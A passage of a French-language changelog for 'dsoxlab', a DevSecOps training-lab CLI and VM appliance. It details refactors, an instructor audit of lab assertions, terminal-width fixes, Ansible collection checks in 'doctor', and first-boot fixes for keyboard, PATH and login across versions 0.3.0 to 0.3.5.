  `cli/_barres.py` tenait, pour chaque outil piloté, une fonction qui lisait les
  événements d'ansible-runner ou de `terraform -json`, gardait l'état de la
  progression dans un `dict` capturé par fermeture, et appelait Rich. Mesuré :
  complexité cognitive de **54** et **77**, profondeur d'imbrication 7 et 8, et
  une cyclomatique de **1** sur la pire des deux, qui la rendait invisible à
  `ruff C901`. Couverture du module : **19 %**, la plus basse du dépôt, parce
  qu'on ne teste pas une fermeture sans monter un terminal.
  La lecture et l'état vivent désormais dans `reporting/evenements.py`, où un
  suivi est un objet qui rend des `Avancement` : les deux fonctions tombent à
  **0** de cognitive et 13 et 10 lignes, `_barres.py` passe à **81 %** de
  couverture et le nouveau module à **95 %**, avec 28 tests qui n'avaient aucun
  moyen d'exister avant. Un suivi ne décide plus d'aucune couleur : il rend un
  sens (`ok`, `echec`), et le style vit en un seul endroit. Rendu vérifié
  inchangé sur un vrai playbook en connexion locale.

- **`dsoxlab instructor audit` : ce qu'un apprenant ne trouvera pas tout seul.**
  `validate-structure` répond à « ce catalogue respecte-t-il le contrat ? » ;
  celle-ci répond à « un apprenant peut-il faire le travail avec ce qu'on lui
  donne ? ». La grille vient d'une lecture de labs à la place d'un apprenant,
  sur six catalogues, et ce qu'elle a trouvé : `linux` (86), `terraform` (91)
  et `kubernetes` (64) donnent tout ce qu'il faut, tandis qu'`ansible` compte
  **39 labs** dont la majorité des assertions ne portent aucun message, soit
  231 assertions muettes sur 302. Les assertions sont lues sur l'arbre
  syntaxique et non à la regex, qui ne voyait pas un message écrit sur la ligne
  suivante et en comptait donc de muettes qui parlaient. Un fichier de tests
  qui ne compile pas n'est plus « zéro assert » mais un manque nommé : `pytest`
  butera dessus de la même façon.
  La grille cherche l'énoncé **où qu'il soit écrit**. Le contrat n'exige pas
  `challenge/README.md`, et `kubernetes` écrit le sien dans `scenario.md` : une
  règle qui n'aurait regardé que le premier aurait déclaré « aucune mission »
  sur ses 64 labs. Il n'existe pas de constat « mission absente », faute de
  pouvoir distinguer mécaniquement un document qui énonce d'un document qui
  explique ; le silence complet reste dit par « aucun cours ».
  Elle compte enfin les messages d'assertion qui portent **les deux langues**
  (`assertions.both_languages` en `--json`). Tout le reste d'un catalogue est
  bilingue : fichiers dupliqués pour ce qui peut l'être, clés `text_en` /
  `text_fr` dans `hints.yaml` pour ce qui ne le peut pas. Les 4 284 messages
  d'assertion des six catalogues sont les derniers textes monolingues que
  rencontre un apprenant anglophone.
  `--export` écrit un dossier qui rassemble cours, mission et tests de chaque
  lab : la pertinence pédagogique ne se mesure pas, mais elle se relit, et ce
  qu'il faut lire était dispersé dans quatre fichiers par lab.
- **`course` découpe le cours même sans `course.yaml`.** Ce fichier n'existe
  dans aucun catalogue (0 sur 310 labs), donc `course` affichait `scenario.md`
  + `README.md` d'un bloc : une médiane de 363 lignes sur `linux`, un maximum
  de 1 080. Le découpage est désormais déduit des titres que les documents
  portent déjà, et son niveau est choisi par document, parce qu'il ne peut pas
  être fixe : `ansible` met quinze titres de niveau 2 par lab, `linux` en met
  deux et cache son cours sous sept titres de niveau 3. Résultat mesuré : 4 à
  16 sections par lab, et la première section d'un lab `linux` passe de 400 à
  70 lignes. `course.yaml` garde la priorité, `--all` rend l'affichage d'un
  bloc, et le sommaire déduit s'annonce comme tel.

- **`list-labs` tient dans le terminal qu'on a.** Ses huit colonnes exigeaient
  160 colonnes pour ne rien tronquer ; à 80 (un terminal ouvert sans
  redimensionnement, un tmux coupé en deux) six d'entre elles tombaient à une
  lettre et le rendu comptait **104 troncatures**. Les largeurs sont désormais
  **mesurées sur les labs affichés**, les colonnes ajoutées par utilité tant
  qu'elles tiennent, et `--long` force les huit. L'identifiant n'est jamais
  rogné, le niveau (`l1`…`l4`) est réservé au même titre que le titre et le
  score, et une colonne qui porte la même valeur partout est écartée : sur
  `python-dsoxlab-training`, afficher `type`, qui vaut « lab » pour les sept
  labs, coûtait seize lignes de repli au titre. 104 troncatures passent à 0.
- **`check` ne déverse plus la sortie brute de pytest.** Il liste les noms des
  tests en échec et le message d'assertion que leur auteur a écrit, qui porte
  le geste de réparation ; la reconstruction d'expression que pytest ajoute
  (`assert False`, `+ where …`) reste sous `-v` et dans `--json`. 75 lignes
  passent à 29.

- **Le parcours d'un nouvel arrivant tient de bout en bout.** Joué pour de
  vrai, en ne tapant que ce que l'écran précédent proposait, il cassait à la
  troisième commande : `dsoxlab demo` affichait un chemin de quatre-vingt-dix
  caractères et un `cd` sur une ligne séparée, et `course`, `check` et `hint`
  échouaient ensuite toutes les trois sur « Lab introuvable » sans dire que
  c'était une question de répertoire. `demo` rend désormais sa démonstration
  **active**, comme `catalog add` le fait depuis toujours, et le pointeur de
  catalogue actif accepte un chemin en plus d'un identifiant. Dans la même
  passe : `next` ne refuse plus quand aucune section n'est active (il proposait
  pourtant ce geste juste après `catalog add`), l'accueil ne dit plus « aucun
  catalogue » quand il en a un d'actif, et `doctor` ne peint plus « 0 lab » en
  rouge juste après une installation réussie.
- **L'accueil ne s'adresse plus qu'à ceux que ça concerne.** Il proposait onze
  gestes et nommait sept termes d'infrastructure (`provider`, `hyperviseur`,
  `provision`, `terraform`, `kvm`…) à quelqu'un qui n'a encore rien installé,
  plus une boucle shell de 94 caractères. Le premier geste est désormais
  `dsoxlab demo`, qui ne clone rien ; le bloc des machines n'apparaît que si le
  catalogue actif en déclare (`infra.hosts` non vide, le critère de `doctor`) ;
  la boucle est partie. 42 lignes deviennent 23, onze gestes quatre, et les
  libellés ne sont plus coupés en fin de ligne.

- **Un catalogue vide dit enfin pourquoi.** « Aucun lab trouvé. » en sortant
  en 0 était la réponse de `list-labs`, `status`, `progress` et `scores` sur un
  poste sans catalogue : un écran léger, et une impasse. Trois causes mènent là,
  et chacune a maintenant son geste : aucun catalogue actif, un catalogue qui
  n'en déclare pas, ou des `lab.yaml` qui lèvent au parsing. Ce dernier cas
  **nomme les fichiers fautifs**, ce qui était le symptôme le plus coûteux à
  diagnostiquer de tout le contrat. Le code de retour ne change pas, et tout
  part sur stderr : `dsoxlab list-labs | grep` reçoit toujours des labs et rien
  d'autre.
- **`doctor` ne laisse plus un rouge sans remédiation.** Juste après une
  installation réussie, il peignait « Labs détectés ✘ KO, 0 lab » avec une
  colonne de remédiation vide, de quoi faire croire à une installation cassée.
  Le geste dépend désormais de la cause : poser un catalogue s'il n'y en a pas,
  corriger les fichiers s'ils lèvent. Et la colonne de remédiation disparaît
  quand il n'y a rien à remédier : vide de haut en bas, elle prenait sa part de
  largeur et faisait tronquer le détail, qui porte la version et le chemin du
  composant. Plus aucune troncature à 80 colonnes.

### Supprimé
### Corrigé

- **Un `terraform output` en échec passait pour « rien n'est provisionné ».**
  Rencontré sur une stack bien debout, dont le cache de plugins avait été vidé :
  `terraform output` répondait `Required plugins are not installed`, les deux
  lecteurs d'outputs avalaient cet échec, et `infra status` concluait que
  l'infrastructure n'était pas provisionnée en proposant `dsoxlab provision`.
  C'est la seule chose à ne pas faire : elle aurait créé un second exemplaire de
  ce qui tournait déjà, et la commande de retrait échouait sans dire pourquoi. La
  règle du dépôt est pourtant écrite : un contrôle qui n'a pas pu REGARDER ne
  conclut jamais. Celui-ci concluait, et faux. La valeur rendue ne change pas,
  parce qu'elle irrigue tous les appelants : ce qui change est que la cause est
  nommée, avec le geste qui la répare (`terraform init` réinstalle les
  providers).

- **`reset` détruisait le travail de l'apprenant sans demander.** `clean`
  confirme et prend `--yes` ; `reset`, qui fait « clean + redémarrage » et
  emporte donc STRICTEMENT PLUS, ne demandait rien. L'asymétrie allait dans le
  mauvais sens : la plus destructrice des deux était la silencieuse. Trouvé lab
  en main, sur un fichier qui venait d'être rempli. `reset` confirme désormais,
  prend `--yes/-y` comme `clean`, et ne prend le verrou du dépôt qu'APRÈS la
  réponse, pour qu'une question que personne ne voit ne bloque jamais un autre
  terminal.
- **`infra status` déversait des lignes de logger brut** avant de dire
  proprement la même chose : un `WARNING … Host x.lab has no IP` par hôte, puis
  « ce lab a besoin d'une VM, et aucune ne tourne ». Baisser le niveau aurait
  perdu un vrai signal, car les deux cas ne se ressemblent pas : sans AUCUN
  output Terraform, rien n'est provisionné, c'est l'état normal avant
  `provision` et l'appelant le dit déjà ; avec des outputs qui ne portent pas
  CET hôte, la stack est debout et il manque une machine. Le premier cas passe
  en `info` (toujours au journal, visible avec `-v`), le second reste un
  avertissement et nomme les hôtes que Terraform connaît.

- **`validate-structure` signalait les `.pyc` de pytest comme des fixtures non
  déclarées.** L'exemption ne couvrait que les fichiers cachés, et
  `__pycache__` ne l'est pas : il apparaît dès qu'un auteur joue la solution de
  son propre lab. Mesuré le 2026-10-16, cela faisait 24 écarts sur
  `devsecops-dsoxlab-training`, tous des `.pyc`, sur un catalogue par ailleurs
  irréprochable. Un contrôle qui crie faux sur le dépôt le plus discipliné est
  la façon la plus sûre de le faire désapprendre. Ce qu'un OUTIL dépose
  (`__pycache__`, `.pytest_cache`, `.ruff_cache`, `*.pyc`, `*.pyo`) est
  désormais exempté, exactement comme un fichier caché.

- **Un message d'échec relayé comptait comme non traduit**, définitivement.
  Sept labs kubernetes écrivent un helper qui reçoit le message en paramètre
  (`def _json(host, args, absent): assert res.rc == 0, absent`) ; les
  appelants passent un `message(en=…, fr=…)`, donc l'apprenant lit bien sa
  langue, mais l'assertion elle-même ne voit qu'un nom. `instructor audit`
  porte désormais une troisième catégorie, `indirects`, comptée ni comme
  bilingue ni comme monolingue, et le constat « langues mélangées » les
  ignore. Les compter comme monolingues laissait sept lignes rouges
  définitives dans un catalogue achevé, et un contrôle qu'on apprend à
  ignorer ne contrôle plus rien ; les compter comme bilingues serait pire,
  puisqu'il suffirait d'affecter une chaîne française à une variable pour
  passer au vert. Seuls un nom nu, un attribut ou un indice sont indirects :
  une chaîne, une f-string ou une concaténation portent un texte et restent
  jugées.

- **L'audit pédagogique ne comptait que les assertions**, et déclarait donc
  trois catalogues entièrement bilingues alors qu'ils portaient encore
  vingt-cinq messages français. `pytest.fail("…")` dit exactement la même
  chose à l'apprenant que `assert condition, "…"`, et il était invisible à la
  mesure. Mesuré le 2026-10-16 sur les six catalogues : **256 échecs
  explicites**, dont 220 pour le seul catalogue terraform. `instructor audit`
  compte désormais les deux formes, y compris `fail(reason=…)` et `fail`
  importé directement, et un échec sans message reste compté comme muet plutôt
  qu'écarté. C'est la règle du module appliquée à lui-même : un contrôle qui
  n'a pas regardé ne conclut jamais au vert.

- **`scripts/check-release.py` prenait un run Dependabot pour la CI** et
  refusait un tag sain. GitHub déclenche des runs pour son propre compte sous
  l'événement `dynamic` (Dependabot Updates, Dependency Graph) : ils tentent
  une mise à jour de dépendance, ils ne construisent pas le commit. Mesuré sur
  `2dffd98`, un « uv in /. - Update » en échec annonçait une CI rouge alors que
  les neuf workflows de `push` étaient verts. Ils sortent du verdict, mais
  restent au rapport : un contrôle qui se trompe de sujet coûte plus cher que
  l'absence de contrôle, parce qu'on apprend à passer outre, et que le jour où
  il a raison personne ne l'écoute.

- **`doctor` contrôle désormais les collections Ansible que le catalogue
  exige**, signalé par deux utilisateurs sur `kubernetes-dsoxlab-training#94` :
  sur une machine fraîche, **tous** les labs de ce catalogue échouaient au `run`
  sur un `couldn't resolve module/action 'community.general.modprobe'`. La cause
  tient en une phrase : `ansible-core` ne fournit que `ansible.builtin`, une
  collection n'est pas un paquet Python, et rien ne l'installait. Le mainteneur
  ne reproduisait pas, pour une raison instructive : sa machine portait douze
  collections accumulées au fil des années. C'est le cas d'école du défaut qu'on
  ne voit jamais chez soi, et exactement ce qu'un diagnostic existe pour dire à
  sa place.

  Le contrôle lit ce que le catalogue déclare lui-même, jamais une liste écrite
  dans dsoxlab : d'abord son `requirements.yml` racine, la convention Ansible,
  qui porte en outre les bornes de version ; à défaut, les modules appelés en
  FQCN par les playbooks que dsoxlab joue (`setup.yaml`, `cleanup.yaml`,
  `shared/`). Les deux sources sont lues, parce que chacune attrape ce que
  l'autre rate : un lookup déclaré mais qu'aucun `module:` ne révèle, et un
  module ajouté dans un `setup.yaml` sans que personne complète la liste. Ce que
  la `solution/` d'un lab appelle ne compte pas : c'est le travail de
  l'apprenant, et souvent le sujet même du lab.

  Une collection manquante est nommée **avec le fichier qui l'exige**, et
  `--fix` joue `ansible-galaxy collection install -r <le requirements.yml du
  catalogue>` quand ce fichier existe : il borne les versions, là où installer
  le nom seul prendrait la dernière publiée. Le catalogue kubernetes écrit
  pourquoi, dans ce fichier même : ses 37 labs ont été validés en
  `community.general` 11.4.7, deux majeures avant la dernière. Un diagnostic ne
  doit pas faire installer une version que personne n'a jouée. Quand
  `ansible-galaxy` ne répond pas, le contrôle sort en `unknown`, jamais en vert,
  et `doctor --strict` a son propre code de sortie (`10`) pour ce cas.

  Mesuré sur les six catalogues : 8 collections exigées sur `ansible`, 3 sur
  `linux`, 1 sur `kubernetes`, aucune hors `ansible.builtin` sur `devsecops`, et
  le contrôle n'apparaît pas du tout sur `terraform` et `python`, qui n'ont
  aucun lab `vm`.

- **Une remédiation portant un chemin long était tronquée**, donc incopiable :
  Rich ne replie pas un mot plus large que sa colonne, il le coupe par un « … ».
  La colonne replie maintenant à l'intérieur des mots.

- **La barre du cours proposait une commande qui partait ailleurs.** Elle
  affichait « → dsoxlab course --next » ; l'apprenant la tapait et tombait sur
  « Aucun lab actif en session », ou pire, sur la section 1 d'un **autre** lab,
  celui que le contexte gardait pour actif. Le rendu passait pourtant bien
  l'identifiant du lab à la chaîne traduite : aucune des deux langues ne le
  plaçait, et le paramètre partait à la poubelle sans un mot. Les deux gestes
  nomment désormais leur lab.
  Deux garde-fous en sortent, parce que ce défaut était invisible à la
  relecture comme aux tests : **tout paramètre passé à `_()` doit être placé
  par la chaîne**, dans les deux langues, et **toute commande citée dans un
  message doit exister**, avec les options qu'elle annonce, vérifiée contre
  l'objet Typer et non contre une liste tenue à la main. Le premier a trouvé
  deux autres paramètres ignorés en silence.


- **La position de lecture du cours suit son lab.** Elle était globale : un
  apprenant qui lisait la section 8 d'un cours, puis ouvrait le cours d'un
  autre lab, tombait directement sur la section 8 de celui-ci, sans sommaire ni
  introduction ; et si le nouveau cours comptait moins de sections, il recevait
  l'écran de fin, « félicitations », sans avoir rien lu. Vérifié en jouant deux
  labs à la suite.
- **`check` groupe les échecs qui partagent une cause.** Sur un lab dont la
  fixture n'est pas posée, les cinq tests rendent le même « lance d'abord
  dsoxlab run » : il s'affichait cinq fois, sur dix lignes.

- **Quatre symboles que personne n'appelait**, et un `if True:` dans
  `infra/ansible.py` qui ne gardait rien tout en indentant 20 lignes :
  `inventaire_du_socle` (une fonction identité), `rapport_sans_journal`,
  `lab_state.ETATS`, et `config.set_active_target`, qui doublait
  `write_context`. `terraform.get_outputs` et `provider_dir` sont gardés en
  sursis, avec un motif écrit : `infra/` est la couche que les dépôts de labs
  importent, et `containers-dsoxlab-training` n'était pas clonable pour
  vérifier.

## [0.3.5] - 2026-10-12

### Corrigé

- **Un lab `vm` en échec ne disait rien de la cause.** `setup.yaml a échoué …
  (rc=4, status=failed). Stats : {}` : c'est tout ce qu'un apprenant recevait,
  et tout ce que le mainteneur recevait aussi — ce qui a rendu
  [kubernetes#94](https://github.com/stephrobert/kubernetes-dsoxlab-training/issues/94)
  indiagnosticable pendant deux jours. dsoxlab savait pourtant :
  ansible-runner lui envoie un événement `runner_on_failed` qui porte le nom
  de la tâche, l'hôte et le message, et `PlaybookResult` capturait déjà la
  sortie complète. Les deux étaient jetés, et le répertoire d'artefacts
  supprimé au retour. L'échec rapporte maintenant **la tâche fautive, l'hôte
  et le message d'ansible** ; quand aucun événement n'a été émis — ce que
  `Stats : {}` signifie précisément — il retombe sur les dernières lignes
  parlantes de la sortie ; et la trace complète est conservée sous
  `~/.local/state/dsoxlab/ansible/`, horodatée pour qu'un second essai
  n'écrase pas le premier.

## [0.3.4] - 2026-10-10

### Ajouté

- **`dsoxlab` tapé seul guide désormais.** Il affichait l'aide de Typer —
  vingt-cinq commandes alignées, sans la moindre indication du premier geste.
  Pour qui ouvre le terminal de l'appliance et tape le seul mot qu'il
  connaisse, c'est un mur. L'accueil dit l'état de la machine en une ligne,
  puis propose **les gestes qui correspondent à cet état** : installer un
  catalogue quand il n'y en a aucun, en choisir un actif quand aucun ne l'est,
  lister et jouer quand tout est prêt. Il se termine par le parcours entier,
  d'une machine vide à un lab noté — car les messages d'erreur de dsoxlab
  nomment chacun le geste suivant, mais il faut les rencontrer un par un pour
  les découvrir. `dsoxlab --help` donne toujours la liste complète, à une
  frappe.
- **L'assistant de premier démarrage demande si l'on veut le bureau.** XFCE
  coûte environ 700 Mo de téléchargement, autant sur le disque, et une part de
  la mémoire et du processeur qui manquera aux machines de lab.
  `30-premier-demarrage.sh` testait déjà `DSOXLAB_APPLIANCE_DESKTOP`, mais
  rien ne le renseignait. Répondre « non » saute l'étape — et l'appliance le
  dit au démarrage suivant, au lieu d'arriver en console sans explication.

### Corrigé

- **Le bureau ne pouvait jamais s'installer sur une machine sans virtualisation
  imbriquée**, c'est-à-dire VirtualBox par défaut — le cas le plus courant chez
  un apprenant. `apt-get update` vivait *dans* la branche `if [ -e /dev/kvm ]`,
  alors que la construction retire délibérément `/var/lib/apt/lists/*` pour
  alléger l'image. Sans index, l'étape 4 cherchait `xfce4` dans un catalogue
  vide et échouait **à chaque démarrage**, toujours avec le même message.
  L'index est désormais reconstruit pour tout le monde, comme une étape à part
  entière, avant toute installation. Reproduit dans deux machines QEMU
  démarrées sur l'image 0.3.3 publiée — l'une avec `/dev/kvm`, l'autre sans —
  ce qui est ce qui a séparé la cause du symptôme.
- **Rien ne disait *pourquoi* ça avait échoué.** La sortie d'`apt` part sur la
  sortie standard du service, donc au journal et à la console **série** ; la
  fenêtre de la machine, `/dev/tty1`, ne recevait que les titres d'étapes. Tout
  le diagnostic existait dans un endroit que personne ne regarde. Chaque étape
  écrit maintenant sa sortie dans `/var/log/dsoxlab/<étape>.log`, et en cas
  d'échec la fenêtre reçoit les lignes d'erreur, le chemin de la trace
  complète, et **la cause probable nommée** quand le motif est reconnaissable :
  index vide, pas de DNS, miroir injoignable, disque plein, verrou d'apt,
  conflit de paquets. Un message inconnu ne reçoit aucune cause inventée —
  seulement sa sortie brute.
- **Le message de fin ne disait rien d'actionnable.** « configuration
  INCOMPLÈTE — bureau — elle recommencera au prochain démarrage » se lisait
  comme une ponctuation, ne désignait aucun sujet, et laissait le lecteur sans
  savoir s'il devait agir. Il énumère désormais chaque étape en échec avec ce
  qu'elle coûte (« la machine démarre en console, sans XFCE »), les deux gestes
  à poser, et le fait que rien n'est perdu.

- **La connexion graphique était tout simplement impossible.**
  `chage -d 0 student` force le changement de mot de passe à la première
  connexion ; en console texte, PAM mène ce dialogue sans problème, mais le
  greeter de LightDM annonce « Changing password for student » puis échoue,
  sans issue visible. L'appliance était livrée avec un bureau dans lequel
  personne ne pouvait ouvrir de session. Le mot de passe est désormais choisi
  par l'**assistant de premier démarrage**, en console, avant `getty` et avant
  que LightDM existe. Sans réponse — démarrage sans personne devant l'écran —
  l'expiration est levée quand même et le mot de passe par défaut reste, parce
  qu'une machine dont la session ne peut pas s'ouvrir est pire qu'une machine
  dont le mot de passe est connu ; mais l'appliance le **dit**, à l'écran et
  dans le mot d'accueil, au lieu de le taire.
- **L'attente du réseau ne mesurait pas ce dont l'étape suivante a besoin.**
  Elle attendait que `deb.debian.org` se *résolve*, alors que l'étape qui suit
  installe dsoxlab depuis **PyPI** — et une résolution n'est pas une
  connexion : un résolveur local peut répondre avant que la route par défaut
  existe. Elle attend maintenant les deux destinations, en HTTPS, et nomme
  celle qui manque.

- **`dsoxlab` n'était pas dans le PATH d'un terminal du bureau.** `uv` installe
  ses outils dans `~/.local/bin`, et le `.profile` de Debian ajoute bien ce
  répertoire au PATH — mais `.profile` n'est lu que par un shell de **login**.
  Un terminal ouvert depuis le bureau XFCE est un shell interactif *non-login* :
  il lit `~/.bashrc`, qui ne touchait pas au PATH. Résultat :
  `~/.local/bin/dsoxlab` existait et `dsoxlab` répondait « command not found »,
  dans la seule fenêtre où un apprenant va le taper. La première configuration,
  elle, utilise `bash -lc` — c'est pourquoi la recette ne l'a jamais vu.
  `~/.bashrc` étend désormais le PATH, et la construction échoue si `uv` reste
  introuvable depuis un shell non-login.



- **Le registre des catalogues en annonçait trois sur six**, et pointait
  `terraform` vers un dépôt renommé. `kubernetes`, `devsecops` et `python`
  manquaient entièrement : `dsoxlab catalog list` montrait donc à un apprenant
  la moitié de ce qui existe. Et `terraform-training` n'est plus qu'une
  redirection vers `terraform-dsoxlab-training`, ce qui marche jusqu'au jour
  où l'ancien nom disparaît. Chaque entrée a été confrontée à l'API GitHub :
  le dépôt existe, il est public, et l'URL est le nom canonique.
- **L'interface restait en anglais alors que l'assistant avait retenu
  « français ».** `DSOXLAB_LANG` était écrit dans `~/.profile`, qu'un terminal
  du bureau ne lit jamais — le même défaut que pour le PATH, trouvé sur la
  même capture d'écran. Il va désormais dans `/etc/environment`, que PAM lit
  pour toutes les sessions : console, SSH et graphique.
- **Un catalogue installé par son URL restait proposé à l'installation.**
  L'accueil comparait les identifiants, or `catalog add <url>` nomme le
  catalogue d'après l'URL et `catalog add <nom>` d'après le manifeste. La
  comparaison porte maintenant sur l'URL du dépôt, qui ne dépend pas de la
  façon dont il a été posé.

### Documentation

- **Faire tourner KVM dans VirtualBox se comporte mal, et la page le dit
  maintenant avant qu'on ne coche la case.** Mesuré le 2026-10-10 :
  `provision` crée les trois machines en deux secondes, puis l'une brûle un
  cœur entier à 100 % sans jamais allouer sa mémoire, et l'appliance finit par
  geler — sans que 16 Go de mémoire et 8 vCPU n'y changent rien. La page donne
  les deux chemins solides pour les labs `vm` et précise que les labs `shell`
  ne sont pas concernés. Le travail pour améliorer cela est en cours.
- L'onglet Processeur de VirtualBox est documenté **en entier, avec une
  capture** : pas seulement la virtualisation imbriquée, mais les deux
  réglages qu'un import peut laisser n'importe où — l'un a donné 1 vCPU et un
  Processing Cap à 1 %, auquel cas la machine n'est pas lente, elle est
  inutilisable. Plus la touche hôte pour atteindre une console texte, et
  comment la changer sur un clavier sans Ctrl droite.

## [0.3.3] - 2026-10-09

### Corrigé

- **L'appliance ne demandait rien, et arrivait en QWERTY** (images jusqu'à la
  0.3.2). Un **assistant de premier démarrage** demande désormais la disposition
  du clavier, le fuseau horaire et la langue de l'interface dsoxlab, sur la
  console de la machine, **avant** l'invite de connexion — le patron d'une
  installation de système. Les menus sont numérotés parce que les chiffres sont
  au même endroit sur toutes les dispositions : répondre « 2 » fonctionne quel
  que soit le clavier que la machine croit avoir, ce qui est précisément le
  problème qu'on résout. Sans réponse il retombe sur le défaut au bout de 30
  secondes, donc un démarrage sans personne devant l'écran — la CI de cette
  image, un serveur distant — n'est jamais bloqué, et `dsoxlab.oobe=0` sur la
  ligne de commande du noyau le saute entièrement. L'image reste livrée en
  **AZERTY français** par défaut.
- **Le correctif de clavier de la 0.3.2 ne fonctionnait pas**, et le nouveau se
  vérifie. Cette version déclarait trois clés debconf là où Debian en documente
  une ; une valeur qu'un `select` refuse fait silencieusement gagner le défaut
  sous `priority=critical`, et l'image publiée portait `XKBLAYOUT="us"`. La
  disposition est maintenant écrite **après** l'installation, dans
  `10-base.sh`, où le build relit ce qu'il a écrit et **échoue** si ce n'est pas
  `fr` — mesuré dans une image construite en local avant de rien publier.
- **Le premier démarrage parlait là où personne ne regardait**, et les deux
  ordres de `console=` avaient ce défaut. Le port série garde `/dev/console`,
  donc le journal complet reste disponible pour la CI et le diagnostic à
  distance ; la fenêtre de la VM reçoit ce que le script écrit explicitement sur
  `/dev/tty1` ; l'invite de connexion porte l'étape courante par `/etc/issue`.
  Trois publics, trois chemins, et aucun qui dépende de la console arrivée en
  dernier sur la ligne de commande du noyau.
- **Trois installations non épinglées** que signalait OpenSSF Scorecard, à juste
  titre : `uv` arrivait par `curl | sh` dans l'image, Packer par un dépôt apt
  tiers non épinglé en CI, et le job KVM résolvait ses dépendances librement
  avec `pip install .`. Les trois emploient désormais le patron que ce dépôt
  applique déjà à actionlint et trufflehog — version déclarée, artefact
  téléchargé, empreinte confrontée au fichier publié — et le job KVM installe
  exactement ce que décrit `uv.lock`.

- **`doctor --fix` proposait `apt install` sur Fedora** (issue #296), où cette
  commande n'existe pas. Les remédiations choisissent désormais le gestionnaire
  de paquets de la machine où elles s'exécutent, et avec lui les bons noms de
  paquets : `virsh` vient de `libvirt-client` — tiré par `libvirt` —,
  `qemu-utils` s'appelle `qemu-img`, et `genisoimage` n'existe plus sur
  Fedora 43, où `xorriso` fournit le `xorrisofs` que le contrôle accepte. Noms
  relevés par `dnf repoquery` sur Fedora 43 et AlmaLinux 10, pas de mémoire.
  apt reste le défaut quand aucun des deux n'est trouvé.

### Modifié

- **L'appliance déclare un disque de 64 Gio** au lieu de 20. Un qcow2 occupe ce
  qu'il contient et non ce qu'il déclare, donc le téléchargement ne grossit
  pas — mais 20 Gio ne tenaient pas en même temps un cluster kubeadm du
  catalogue Kubernetes, les images de base de deux autres catalogues et le
  travail de l'apprenant. Agrandir le disque après coup suppose de
  redimensionner la partition *et* le système de fichiers dans la VM : un geste
  que personne n'a à connaître pour suivre une formation.
- **Le job KVM ne dépend plus de la disponibilité d'un miroir Debian.** Il
  récupère lui-même l'image de base, avec reprises et deux miroirs de repli, la
  sert sur la boucle locale et donne l'adresse à la pile de test par
  `providers.kvm.image_url_<distro>`, l'override que le contrat documente. Le
  job mesurait la disponibilité d'un miroir aussi souvent que le template ; il
  ne mesure plus que le template.

## [0.3.2] - 2026-10-09

### Corrigé

- **L'appliance arrivait en QWERTY, sans moyen d'en changer** (images jusqu'à la
  0.3.1). L'image est désormais construite en **AZERTY français** et embarque
  `console-setup` et `keyboard-configuration` — sans eux, `loadkeys fr`
  répondait `unable to open file fr`, faute de toute disposition française sur
  le disque. La disposition reste une variable de build (`-var keymap=us`), et
  la locale du système reste l'anglais à dessein : un message d'erreur se
  cherche mot pour mot dans un moteur de recherche, ce qui est la raison même
  pour laquelle le journal de dsoxlab s'écrit en anglais. `fr_FR.UTF-8` est tout
  de même générée : basculer est une commande, pas une réinstallation.
- **Le premier démarrage écrivait son journal là où personne ne regardait.** Son
  service porte bien `StandardOutput=journal+console`, mais la ligne de commande
  du noyau disait `console=tty0 console=ttyS0`, et `/dev/console` est la
  **dernière** console déclarée : tout partait sur le port série, pendant que la
  fenêtre de la VM n'affichait qu'une invite de connexion. Remonté en ces
  termes : « je ne vois pas que la phase d'installation tourne, on voit un
  login ». L'ordre est inversé, la fenêtre reçoit donc `/dev/console` et la
  série garde les messages du noyau pour la CI et le diagnostic à distance. Le
  premier démarrage écrit en outre son étape courante dans `/etc/issue`, que
  `getty` relit à chaque invite : une touche Entrée dit maintenant où il en est,
  et un échec nomme les étapes manquées au lieu de laisser une invite ordinaire.

- **Le build de l'appliance mourait sur un seul miroir injoignable** (build de
  la v0.3.1). Sa première requête réseau résout l'ISO netinst Debian et son
  empreinte depuis `cdimage.debian.org` ; cet hôte n'a rien répondu pendant
  135 secondes, et le job s'est arrêté là — avant Packer, avant tout ce que ce
  dépôt maîtrise. La release, elle, était bonne et publiée sur PyPI : seules les
  images n'ont jamais été construites. L'étape récupère maintenant `SHA256SUMS`
  **une fois** au lieu de deux, réessaie avec un délai de connexion, et bascule
  sur les autres miroirs primaires de Debian. Une dépendance externe sans
  solution de repli est un point de défaillance unique, quelle que soit la
  rigueur du reste.

## [0.3.1] - 2026-10-09

### Ajouté

- **Un lab `shell` peut préparer son terrain** (issue #298). Il porte, s'il le
  veut, `setup.yaml` et `cleanup.yaml`, les mêmes playbooks qu'un lab `vm`,
  joués sur `localhost` en connexion locale : `run` après les fixtures, `clean`
  avant d'effacer le répertoire de travail, `reset` les deux. Les playbooks
  reçoivent `lab_id`, `lab_workdir` et `lab_state_dir`, un répertoire d'état
  hors du répertoire de travail, que `check` exporte aux tests sous
  `LAB_STATE_DIR`. Les épreuves de niveau Terraform en ont besoin pour monter
  des machines, un stockage partagé et une panne tirée au hasard sans la
  livrer à l'apprenant. Un lab `shell` sans ces fichiers ne change pas.

## [0.3.0] - 2026-09-30

### Corrigé

- **Les images de l'appliance étaient nommées d'après la branche et non la
  version** (build de cette release). Un `workflow_dispatch` — la façon de
  rattraper un build manqué — tourne sur `main`, et les images s'appelaient donc
  `dsoxlab-appliance-main.ova`. Elles s'attachaient pourtant à la bonne Release,
  si bien que la documentation annonçait un fichier introuvable. Le nom vient
  désormais du **tag visé**, ce que l'étape d'attachement employait déjà.
- **La fabrique de l'appliance refusait au lieu de nettoyer** (build de cette
  release même). Debian a publié un noyau entre l'ISO et le build : l'installateur
  pose le sien **explicitement**, donc `apt-get autoremove` n'y touche jamais, et
  le `full-upgrade` en ajoute un plus récent à côté. Le script de nettoyage
  sortait alors en 1 sur son propre garde-fou — « plus d'un noyau installé » — qui
  avait raison sur le poids (170 Mio) et tort sur le geste. Il garde désormais le
  noyau qui bootera, purge les autres, et le garde-fou porte sur le **résultat**.

### Ajouté

- **`infra.bootstrap` : le socle d'un catalogue, joué une fois après le
  provisionnement** (issue #213). Un catalogue Kubernetes doit poser un cluster
  kubeadm avant que le moindre lab ait un sens — containerd, le dépôt
  `pkgs.k8s.io`, `kubeadm init`, un CNI, l'attente du nœud `Ready`. Plusieurs
  minutes, et cette base appartient au **catalogue**, à aucun lab en particulier.

  Il n'existait aucun point d'accroche après le provisionnement, donc chaque
  `setup.yaml` devait inclure `../../shared/kubeadm-cluster.yml`. Ça marchait, et
  ça coûtait trois choses : un auteur peut l'oublier, et son lab échoue alors sur
  une machine nue sans que le message dise pourquoi ; le chemin relatif couple le
  lab à sa profondeur dans `labs/`, donc réorganiser les sections casse tous les
